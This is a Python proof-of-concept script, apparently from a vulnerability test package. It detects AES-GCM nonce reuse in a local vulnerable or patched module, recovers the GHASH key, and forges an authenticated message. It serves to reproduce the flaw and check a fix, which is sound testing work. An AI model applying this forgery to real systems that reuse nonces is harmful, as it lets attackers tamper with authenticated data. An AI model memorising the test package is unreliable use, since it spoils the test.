#!/usr/bin/env python3
"""PoC: detect AES-GCM nonce reuse and forge a message with a recovered H.

Usage:
    python scripts/poc.py                    # runs against env/vuln_app.py
    python scripts/poc.py --module patched_app   # runs against env/patched_app.py

Exit codes:
    0  vulnerability reproduced (nonce-reuse pair ratio >= 0.85)
    1  vulnerability not reproduced (ratio < 0.85)
"""

from __future__ import annotations

import argparse
import importlib.util
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
MESSAGES = 200
REUSE_THRESHOLD = 0.85
TEST_KEY = bytes(range(32))
# 16-byte plaintext so the ciphertext is exactly one GHASH block.
BASE_PLAINTEXT = b"message-00000000"
FORGED_PLAINTEXT = b"attacker-forged!"

_R = 0xE1000000000000000000000000000000
_FIELD_ONE = 1 << 127


def _gf_mul(x: int, y: int) -> int:
    """Multiply two elements of GF(2^128) in GCM bit order."""
    z = 0
    v = y
    for i in range(128):
        if (x >> (127 - i)) & 1:
            z ^= v
        if v & 1:
            v = (v >> 1) ^ _R
        else:
            v >>= 1
    return z


def _gf_pow(x: int, exponent: int) -> int:
    """Raise a GF(2^128) element to ``exponent`` by square-and-multiply."""
    result = _FIELD_ONE
    base = x
    exp = exponent
    while exp:
        if exp & 1:
            result = _gf_mul(result, base)
        base = _gf_mul(base, base)
        exp >>= 1
    return result


def _gf_inv(x: int) -> int:
    """Multiplicative inverse in GF(2^128): x^(2^128 - 2)."""
    return _gf_pow(x, (1 << 128) - 2)


def _gf_sqrt(x: int) -> int:
    """Square root in GF(2^128): squaring is a bijection, inverse is x^(2^127)."""
    result = x
    for _ in range(127):
        result = _gf_mul(result, result)
    return result


def _ghash_single_block(ciphertext_block: bytes, h: int) -> int:
    """GHASH_H of one 16-byte ciphertext block with empty AAD."""
    c_int = int.from_bytes(ciphertext_block, "big")
    length_block = int.from_bytes((0).to_bytes(8, "big") + (128).to_bytes(8, "big"), "big")
    x1 = _gf_mul(c_int, h)
    return _gf_mul(x1 ^ length_block, h)


def load_module(env_dir: Path, module_name: str):
    """Import ``<env_dir>/<module_name>.py`` under a unique module name."""
    path = env_dir / f"{module_name}.py"
    if not path.is_file():
        raise FileNotFoundError(f"module not found: {path}")
    spec = importlib.util.spec_from_file_location(f"_b6_poc_{module_name}", path)
    if spec is None or spec.loader is None:
        raise ImportError(f"cannot load module: {path}")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def run_poc(module) -> dict:
    """Encrypt ``MESSAGES`` messages, measure nonce reuse, attempt a forgery."""
    cipher = module.AesGcmCipher(TEST_KEY)
    envelopes: list[bytes] = []
    plaintexts: list[bytes] = []
    decrypt_ok: list[bool] = []

    for i in range(MESSAGES):
        plaintext = BASE_PLAINTEXT if i == 0 else b"message-%08d" % i
        assert len(plaintext) == 16
        envelope = cipher.encrypt(plaintext)
        envelopes.append(envelope)
        plaintexts.append(plaintext)
        try:
            recovered = cipher.decrypt(envelope)
            decrypt_ok.append(recovered == plaintext)
        except Exception:
            decrypt_ok.append(False)

    nonces = [env[:12] for env in envelopes]
    total_pairs = 0
    reuse_pairs = 0
    for i in range(MESSAGES):
        if not decrypt_ok[i]:
            continue
        for j in range(i + 1, MESSAGES):
            if not decrypt_ok[j]:
                continue
            total_pairs += 1
            if nonces[i] == nonces[j]:
                reuse_pairs += 1

    ratio = (reuse_pairs / total_pairs) if total_pairs else 0.0

    # Forgery: from two tags sharing a nonce, recover H^2 = (T1^T2)/(C1^C2),
    # take the unique square root H, then compute a valid tag for a new
    # ciphertext under the reused nonce.
    forgery_attempted = False
    forgery_accepted = False
    recovered_h = False
    if total_pairs and reuse_pairs:
        i = j = None
        lookup: dict[bytes, int] = {}
        for idx, nonce in enumerate(nonces):
            if nonce in lookup:
                i, j = lookup[nonce], idx
                break
            lookup[nonce] = idx
        if i is not None and j is not None and len(envelopes[i]) == 44 and len(envelopes[j]) == 44:
            nonce = envelopes[i][:12]
            c1 = envelopes[i][12:-16]
            t1 = int.from_bytes(envelopes[i][-16:], "big")
            c2 = envelopes[j][12:-16]
            t2 = int.from_bytes(envelopes[j][-16:], "big")
            delta_c = int.from_bytes(c1, "big") ^ int.from_bytes(c2, "big")
            delta_t = t1 ^ t2
            if delta_c != 0:
                h_squared = _gf_mul(delta_t, _gf_inv(delta_c))
                h = _gf_sqrt(h_squared)
                # Verify recovered H reproduces both tags up to the unknown
                # E_K(J0), which cancels in T1 ^ T2.
                g1 = _ghash_single_block(c1, h)
                g2 = _ghash_single_block(c2, h)
                recovered_h = ((t1 ^ g1) == (t2 ^ g2))
                if recovered_h:
                    forgery_attempted = True
                    def xor(a: bytes, b: bytes) -> bytes:
                        return bytes(x ^ y for x, y in zip(a, b))

                    # Same nonce => same keystream, so c3 decrypts to
                    # FORGED_PLAINTEXT when derived from known p1/c1.
                    c3 = xor(xor(c1, plaintexts[i]), FORGED_PLAINTEXT)
                    g3 = _ghash_single_block(c3, h)
                    e_j0 = t1 ^ g1
                    forged_tag = (e_j0 ^ g3).to_bytes(16, "big")
                    try:
                        recovered_pt = cipher.decrypt(nonce + c3 + forged_tag)
                        forgery_accepted = recovered_pt == FORGED_PLAINTEXT
                    except Exception:
                        forgery_accepted = False

    return {
        "messages": MESSAGES,
        "successful_decryptions": sum(decrypt_ok),
        "distinct_nonces": len(set(nonces)),
        "total_decryptable_pairs": total_pairs,
        "nonce_reuse_pairs": reuse_pairs,
        "nonce_reuse_pair_ratio": round(ratio, 4),
        "threshold": REUSE_THRESHOLD,
        "vulnerable": ratio >= REUSE_THRESHOLD,
        "ghash_key_recovered": recovered_h,
        "forgery_attempted": forgery_attempted,
        "forgery_accepted": forgery_accepted,
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--module", default="vuln_app", help="module name under env/")
    parser.add_argument("--env-dir", default=str(ROOT / "env"))
    parser.add_argument("--json", action="store_true", help="emit JSON only")
    args = parser.parse_args(argv)

    module = load_module(Path(args.env_dir), args.module)
    result = run_poc(module)
    exit_code = 0 if result["vulnerable"] else 1

    if args.json:
        import json

        print(json.dumps({**result, "module": args.module, "exit_code": exit_code}, indent=2))
    else:
        print(f"module={args.module}")
        print(f"messages={result['messages']}")
        print(f"successful_decryptions={result['successful_decryptions']}")
        print(f"distinct_nonces={result['distinct_nonces']}")
        print(f"total_decryptable_pairs={result['total_decryptable_pairs']}")
        print(f"nonce_reuse_pairs={result['nonce_reuse_pairs']}")
        print(f"nonce_reuse_pair_ratio={result['nonce_reuse_pair_ratio']:.4f}")
        print(f"threshold={result['threshold']}")
        print(f"vulnerable={'yes' if result['vulnerable'] else 'no'}")
        print(f"ghash_key_recovered={'yes' if result['ghash_key_recovered'] else 'no'}")
        print(f"forgery_attempted={'yes' if result['forgery_attempted'] else 'no'}")
        print(f"forgery_accepted={'yes' if result['forgery_accepted'] else 'no'}")
        print(f"exit_code={exit_code}")
    return exit_code


if __name__ == "__main__":
    sys.exit(main())
